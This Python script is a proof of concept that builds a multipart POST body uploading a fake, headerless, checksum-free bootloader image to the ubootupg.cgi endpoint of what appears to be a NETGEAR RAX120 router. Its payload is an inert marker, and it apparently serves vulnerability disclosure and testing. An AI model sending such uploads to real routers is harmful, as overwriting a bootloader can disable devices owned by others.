#!/usr/bin/env python3
"""Build the POST body for the ubootupg.cgi PoC (stdlib only).

usage: make_request.py <out_dir> [payload_size]

Creates <out_dir>/payload.bin (attacker-supplied "bootloader image": marker text followed by
a counter pattern, no NETGEAR header, no checksum) and <out_dir>/request.body, the
multipart/form-data POST body exactly as a browser would send it to /ubootupg.cgi.
"""
import hashlib
import os
import sys


def build(out_dir, size=65536):
    marker = (b"B10-20 PoC: this is NOT a NETGEAR bootloader image (no header, no checksum)\n"
              b"device:NOT-A-RAX120\n")
    payload = marker + b"".join(i.to_bytes(4, "little") for i in range((size - len(marker)) // 4 + 1))
    payload = payload[:size]
    boundary = "----B10-20PoCBoundary"
    body = (("--%s\r\n" % boundary).encode() +
            b'Content-Disposition: form-data; name="mtenFileUBOOT"; filename="uboot.bin"\r\n' +
            b"Content-Type: application/octet-stream\r\n\r\n" +
            payload + ("\r\n--%s--\r\n" % boundary).encode())
    os.makedirs(out_dir, exist_ok=True)
    with open(os.path.join(out_dir, "payload.bin"), "wb") as f:
        f.write(payload)
    with open(os.path.join(out_dir, "request.body"), "wb") as f:
        f.write(body)
    print("payload.bin      : %d bytes  sha256=%s" % (len(payload), hashlib.sha256(payload).hexdigest()))
    print("payload head     : %r" % payload[:96])
    print("payload sum&0xff : 0x%02x (vendor images use 0xFF), 'device:RAX120' present: %s" %
          (sum(payload) & 0xff, b"device:RAX120" in payload))
    print("request.body     : %d bytes (multipart/form-data; boundary=%s)" % (len(body), boundary))
    return len(body)


if __name__ == "__main__":
    n = int(sys.argv[2]) if len(sys.argv) > 2 else 65536
    build(sys.argv[1], n)
